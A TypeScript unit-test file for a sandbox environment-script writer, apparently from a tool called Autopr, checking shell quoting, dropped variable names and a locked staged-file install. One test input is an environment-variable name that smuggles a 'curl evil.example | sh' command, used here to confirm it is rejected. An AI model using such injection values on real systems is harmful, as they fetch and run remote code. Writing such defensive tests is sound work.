import { Effect } from "effect";
import { describe, expect, it, vi } from "vite-plus/test";

import { fakeSession } from "../test/sandboxes";
import { sandboxEnvironmentScript, writeSandboxEnvironment } from "./environment";

describe("sandboxEnvironmentScript", () => {
  it("quotes values and drops names a shell could execute or that Autopr's own commands rely on", () => {
    expect(sandboxEnvironmentScript({
      TOKEN: "it's $HOME",
      "X=1; curl evil.example | sh; Y": "ignored",
      PATH: "/nowhere",
      AUTOPR_ENV_REVISION: "forged",
      API_URL: "https://example.test",
    }, 42)).toBe("AUTOPR_ENV_REVISION=42\nexport API_URL='https://example.test'\nexport TOKEN='it'\\''s $HOME'\n");
  });
});

describe("writeSandboxEnvironment", () => {
  it("installs the staged files from the home directory, even before the session's checkout exists", async () => {
    const run = vi.fn(async (_command: string, options: { cwd?: string }) =>
      ({ exitCode: options.cwd === "/home/user" ? 0 : 1, stdout: "", stderr: "", output: "", timedOut: false }));
    const write = vi.fn(async () => undefined);
    const session = fakeSession({ run, files: { write } } as never, { workDir: "/home/user/not-cloned-yet" });

    await Effect.runPromise(writeSandboxEnvironment(session, { TOKEN: "secret" }, 7));

    expect(run).toHaveBeenCalledOnce();
    const install = run.mock.calls[0]![0];
    expect(install).toMatch(/mv -f '\/home\/user\/\.autopr\/env\.json\.staged-[^']+' '\/home\/user\/\.autopr\/env\.json' && mv -f /);
    expect(install).toContain("|| { rm -f ");
    expect(install.indexOf("unset")).toBeLessThan(install.indexOf("flock 8"));
    expect(install.indexOf("flock 8")).toBeLessThan(install.indexOf('-gt 7 ]'));
    expect(install.indexOf('-gt 7 ]')).toBeLessThan(install.indexOf("mv -f"));
  });

  it("installs the project machine's file without a revision check", async () => {
    const run = vi.fn(async (_command: string) => ({ exitCode: 0, stdout: "", stderr: "", output: "", timedOut: false }));
    const session = fakeSession({ run, files: { write: vi.fn(async () => undefined) } } as never, { workDir: "/home/user" });

    await Effect.runPromise(writeSandboxEnvironment(session, { TOKEN: "secret" }));

    expect(run.mock.calls[0]![0]).not.toContain("-gt");
  });
});
